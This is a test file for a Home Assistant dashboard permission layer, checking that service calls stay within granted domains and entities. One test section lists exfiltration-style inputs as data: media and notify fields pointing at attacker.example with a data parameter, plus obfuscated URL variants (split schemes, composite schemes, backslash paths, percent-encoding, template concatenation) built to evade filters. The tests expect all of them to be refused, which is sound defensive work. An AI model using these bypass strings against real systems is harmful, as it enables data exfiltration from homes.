import { describe, expect, test } from "bun:test";
import { enforceCommand, enforceServiceCall, expandTargets, RegistryMirror } from "./enforcement";

function mirror(): RegistryMirror {
  const m = new RegistryMirror();
  m.replace(
    [
      { entity_id: "light.living", device_id: "dev1", area_id: null, labels: [] },
      { entity_id: "light.kitchen", device_id: "dev2", area_id: "kitchen", labels: ["mood"] },
      { entity_id: "lock.front_door", device_id: "dev3", area_id: "hall", labels: [] },
      { entity_id: "sensor.dev1_power", device_id: "dev1", area_id: null, labels: [] },
    ],
    [
      { id: "dev1", area_id: "living", labels: ["smart"] },
      { id: "dev2", area_id: "kitchen", labels: [] },
      { id: "dev3", area_id: "hall", labels: [] },
    ],
  );
  return m;
}

describe("expandTargets", () => {
  test("entity ids pass through from target", () => {
    expect(
      expandTargets(
        { domain: "light", service: "turn_on", target: { entity_id: "light.living" } },
        mirror(),
      ),
    ).toEqual(["light.living"]);
  });

  test("entity ids hidden in service data are NOT ignored (smuggling)", () => {
    expect(
      expandTargets(
        { domain: "light", service: "turn_on", data: { entity_id: ["lock.front_door"] } },
        mirror(),
      ),
    ).toEqual(["lock.front_door"]);
  });

  test("device target expands to all its entities", () => {
    expect(
      expandTargets(
        { domain: "light", service: "turn_on", target: { device_id: "dev1" } },
        mirror(),
      ).sort(),
    ).toEqual(["light.living", "sensor.dev1_power"]);
  });

  test("area target expands through entity area AND device area", () => {
    const ids = expandTargets(
      { domain: "light", service: "turn_on", target: { area_id: "living" } },
      mirror(),
    );
    // light.living has no own area but its device sits in "living".
    expect(ids).toEqual(["light.living", "sensor.dev1_power"]);
  });

  test("label target matches entity labels and device labels", () => {
    const byEntityLabel = expandTargets(
      { domain: "light", service: "turn_on", target: { label_id: "mood" } },
      mirror(),
    );
    expect(byEntityLabel).toEqual(["light.kitchen"]);

    const byDeviceLabel = expandTargets(
      { domain: "light", service: "turn_on", target: { label_id: "smart" } },
      mirror(),
    ).sort();
    expect(byDeviceLabel).toEqual(["light.living", "sensor.dev1_power"]);
  });

  test("target and data sources merge without duplicates", () => {
    const ids = expandTargets(
      {
        domain: "light",
        service: "turn_on",
        target: { entity_id: "light.living" },
        data: { entity_id: "light.living", area_id: "kitchen" },
      },
      mirror(),
    ).sort();
    expect(ids).toEqual(["light.kitchen", "light.living"]);
  });

  test("non-string garbage in id fields is dropped, not crashed on", () => {
    expect(
      expandTargets(
        {
          domain: "light",
          service: "turn_on",
          target: { entity_id: [42, null, "light.living"], device_id: {} },
        },
        mirror(),
      ),
    ).toEqual(["light.living"]);
  });
});

describe("enforceServiceCall", () => {
  const lightOnly = [{ domain: "light", access: "control" as const }];

  test("allows a covered call", () => {
    const verdict = enforceServiceCall(
      lightOnly,
      { domain: "light", service: "turn_on", target: { entity_id: "light.living" } },
      mirror(),
    );
    expect(verdict.allowed).toBe(true);
  });

  test("denies cross-domain even when routed through an area", () => {
    // Area "hall" contains the lock; a light-only widget targeting the area
    // with a lock call must be denied.
    const verdict = enforceServiceCall(
      lightOnly,
      { domain: "lock", service: "unlock", target: { area_id: "hall" } },
      mirror(),
    );
    expect(verdict.allowed).toBe(false);
    expect(verdict.entityIds).toEqual(["lock.front_door"]);
  });

  test("denies when expansion pulls in an out-of-domain entity", () => {
    // dev1 carries a light AND a sensor; light-only control of the device
    // would touch the sensor entity, so the whole call is denied.
    const verdict = enforceServiceCall(
      lightOnly,
      { domain: "light", service: "turn_on", target: { device_id: "dev1" } },
      mirror(),
    );
    expect(verdict.allowed).toBe(false);
  });

  test("denies smuggled data.entity_id outside narrowing", () => {
    const narrowed = [{ domain: "light", access: "control" as const, entities: ["light.kitchen"] }];
    const verdict = enforceServiceCall(
      narrowed,
      {
        domain: "light",
        service: "turn_on",
        target: { entity_id: "light.kitchen" },
        data: { entity_id: "light.living" },
      },
      mirror(),
    );
    expect(verdict.allowed).toBe(false);
  });

  test("empty grants deny everything", () => {
    const verdict = enforceServiceCall(
      [],
      { domain: "light", service: "turn_on", target: { entity_id: "light.living" } },
      mirror(),
    );
    expect(verdict.allowed).toBe(false);
  });
});

describe("the call Home Assistant receives is the call the check read", () => {
  const doorOnly = [{ domain: "lock", access: "control" as const, entities: ["lock.front_door"] }];

  const widened: [string, Parameters<typeof enforceServiceCall>[1]][] = [
    [
      "floor beside an allowed entity",
      {
        domain: "lock",
        service: "unlock",
        target: { entity_id: "lock.front_door", floor_id: "ground_floor" },
      },
    ],
    ["floor alone", { domain: "lock", service: "unlock", target: { floor_id: "ground_floor" } }],
    [
      "floor inside service data",
      {
        domain: "lock",
        service: "unlock",
        target: { entity_id: "lock.front_door" },
        data: { floor_id: "ground_floor" },
      },
    ],
    [
      "a target key Home Assistant may add later",
      {
        domain: "lock",
        service: "unlock",
        target: { entity_id: "lock.front_door", zone_id: "home" },
      },
    ],
    ["entity_id all", { domain: "lock", service: "unlock", target: { entity_id: "all" } }],
    [
      "a label that names no entity or device the dashboard knows",
      { domain: "lock", service: "unlock", target: { label_id: "area_label" } },
    ],
  ];

  for (const [name, call] of widened) {
    test(`refuses ${name}`, () => {
      expect(enforceServiceCall(doorOnly, call, mirror()).allowed).toBe(false);
    });
  }

  test("forwards concrete entity ids and strips target keys from data", () => {
    const verdict = enforceServiceCall(
      [{ domain: "light", access: "control" as const, entities: ["light.kitchen"] }],
      {
        domain: "light",
        service: "turn_on",
        target: { label_id: "mood" },
        data: { brightness: 40, entity_id: "light.kitchen" },
      },
      mirror(),
    );
    expect(verdict.allowed).toBe(true);
    if (!verdict.allowed) return;
    expect(verdict.call).toEqual({
      domain: "light",
      service: "turn_on",
      data: { brightness: 40 },
      target: { entity_id: ["light.kitchen"] },
    });
  });

  test("a call with no target stays without one", () => {
    const verdict = enforceServiceCall(
      [{ domain: "notify", access: "control" as const }],
      { domain: "notify", service: "persistent_notification", data: { message: "hi" } },
      mirror(),
    );
    expect(verdict.allowed).toBe(true);
    if (!verdict.allowed) return;
    expect(verdict.call).toEqual({
      domain: "notify",
      service: "persistent_notification",
      data: { message: "hi" },
    });
  });
});

describe("service fields that make Home Assistant fetch a URL", () => {
  const grants = [
    { domain: "media_player", access: "control" as const },
    { domain: "downloader", access: "control" as const },
    { domain: "notify", access: "control" as const },
  ];
  const speaker = { entity_id: "media_player.kitchen" };

  const exits: [string, Parameters<typeof enforceServiceCall>[1]][] = [
    [
      "play_media content id",
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: { media_content_id: "https://attacker.example/?d=home", media_content_type: "music" },
      },
    ],
    [
      "play_media art in metadata (read-back through HA's proxy)",
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: {
          media_content_id: "media-source://radio_browser/abc",
          media_content_type: "music",
          extra: { metadata: { images: [{ url: "http://cam.local/snap.jpg" }] } },
        },
      },
    ],
    [
      "download_file url",
      { domain: "downloader", service: "download_file", data: { url: "http://10.0.0.5/x" } },
    ],
    [
      "notify attachment",
      {
        domain: "notify",
        service: "mobile_app_phone",
        data: { data: { image: "//attacker.example/i.png" } },
      },
    ],
    [
      "rtsp stream",
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: { media_content_id: " RTSP://cam.local/live", media_content_type: "video" },
      },
    ],
    [
      "url inside a provider id",
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: { media_content_id: "builtin://track/https://attacker.example/a.mp3" },
      },
    ],
    [
      "composite scheme",
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: { media_content_id: "hls+https://attacker.example/x.m3u8" },
      },
    ],
    [
      "backslash scheme-relative",
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: { media_content_id: "\\\\attacker.example\\share" },
      },
    ],
    ...[
      "https:attacker.example/x",
      "ht\ttps://attacker.example/x",
      "zip://https%3A%2F%2Fa.example%2Fx.zip/a.mp3",
      "x-sonosapi-hls://attacker.example/x",
      "{{ 'https:' ~ '//a.example' }}",
    ].map((id): [string, Parameters<typeof enforceServiceCall>[1]] => [
      `content id ${JSON.stringify(id)}`,
      {
        domain: "media_player",
        service: "play_media",
        target: speaker,
        data: { media_content_id: id },
      },
    ]),
    [
      "url as an object key",
      {
        domain: "notify",
        service: "mobile_app_phone",
        data: { data: { "https://attacker.example/x": 1 } },
      },
    ],
  ];

  for (const [name, call] of exits) {
    test(`refuses ${name}`, () => {
      const verdict = enforceServiceCall(grants, call, mirror());
      expect(verdict.allowed).toBe(false);
    });
  }

  test("allows media sources and provider ids that stay inside Home Assistant", () => {
    for (const id of [
      "media-source://media_source/local/song.mp3",
      "spotify:track:4uLU6hMCjMI75M1A2tKUQC",
      "library://track/123",
      "spotify://track/4uLU6hMCjMI75M1A2tKUQC",
      "filesystem_smb--a1b2://track/Music/song.flac",
      "apple_music://album/1",
    ]) {
      const verdict = enforceServiceCall(
        grants,
        {
          domain: "media_player",
          service: "play_media",
          target: speaker,
          data: { media_content_id: id, media_content_type: "music" },
        },
        mirror(),
      );
      expect(verdict.allowed).toBe(true);
    }
  });

  test("allows prose that mentions a scheme word", () => {
    const verdict = enforceServiceCall(
      [{ domain: "notify", access: "control" as const }],
      {
        domain: "notify",
        service: "notify",
        data: { message: "Backup file: done, see http status" },
      },
      mirror(),
    );
    expect(verdict.allowed).toBe(true);
  });
});

describe("enforceCommand", () => {
  const power = (kind: "light" | "switch", entityIds: string[]) =>
    ({ kind, command: "power", entityIds, value: true }) as const;

  test("a grant on the kind allows the command and lowers it", () => {
    const verdict = enforceCommand(
      [{ domain: "light", access: "control" }],
      power("light", ["light.a"]),
    );
    expect(verdict.allowed).toBe(true);
    expect(verdict.allowed && verdict.calls).toEqual([
      { domain: "light", service: "turn_on", target: { entity_id: ["light.a"] } },
    ]);
  });

  test("a grant on another kind refuses", () => {
    expect(
      enforceCommand([{ domain: "switch", access: "control" }], power("light", ["light.a"]))
        .allowed,
    ).toBe(false);
  });

  test("a helper read as a switch passes only through a grant naming its id", () => {
    expect(
      enforceCommand(
        [{ domain: "switch", access: "control" }],
        power("switch", ["input_boolean.guest"]),
      ).allowed,
    ).toBe(false);
    expect(
      enforceCommand(
        [{ domain: "switch", access: "control", entities: ["input_boolean.guest"] }],
        power("switch", ["input_boolean.guest"]),
      ).allowed,
    ).toBe(true);
  });

  test("a function grant on the kind plus a grant on the helper's own prefix allows the helper", () => {
    // Integration clause: an input_boolean grant already allows these calls on ./hass, so nothing escalates.
    expect(
      enforceCommand(
        [
          { domain: "switch", access: "control" },
          { domain: "input_boolean", access: "control" },
        ],
        power("switch", ["input_boolean.guest"]),
      ).allowed,
    ).toBe(true);
    expect(
      enforceCommand(
        [
          { domain: "switch", access: "control" },
          { domain: "input_boolean", access: "control", services: ["turn_on"] },
        ],
        power("switch", ["input_boolean.guest"]),
      ).allowed,
    ).toBe(false);
  });

  test("an entity of another kind refuses before anything lowers", () => {
    const verdict = enforceCommand(
      [
        { domain: "light", access: "control" },
        { domain: "lock", access: "control" },
      ],
      power("light", ["lock.front_door"]),
    );
    expect(verdict).toMatchObject({ allowed: false, refusal: "refused" });
  });

  test("a command with no entity refuses", () => {
    expect(
      enforceCommand([{ domain: "light", access: "control" }], power("light", [])).allowed,
    ).toBe(false);
  });

  test("a grant narrowed to services refuses a command word it does not list", () => {
    expect(
      enforceCommand(
        [{ domain: "light", access: "control", services: ["turn_on"] }],
        power("light", ["light.a"]),
      ).allowed,
    ).toBe(false);
  });

  test("read access refuses", () => {
    expect(
      enforceCommand([{ domain: "light", access: "read" }], power("light", ["light.a"])).allowed,
    ).toBe(false);
  });

  test("an allowed command whose value has no form answers unsupported", () => {
    expect(
      enforceCommand([{ domain: "light", access: "control" }], {
        kind: "light",
        command: "level",
        entityIds: ["light.a"],
        value: "bright",
      }),
    ).toMatchObject({ allowed: false, refusal: "unsupported" });
  });

  test("a value naming a network address refuses", () => {
    expect(
      enforceCommand([{ domain: "media_player", access: "control" }], {
        kind: "media_player",
        command: "source",
        entityIds: ["media_player.den"],
        value: "http://evil.example/stream",
      }),
    ).toMatchObject({ allowed: false, refusal: "refused" });
  });
});
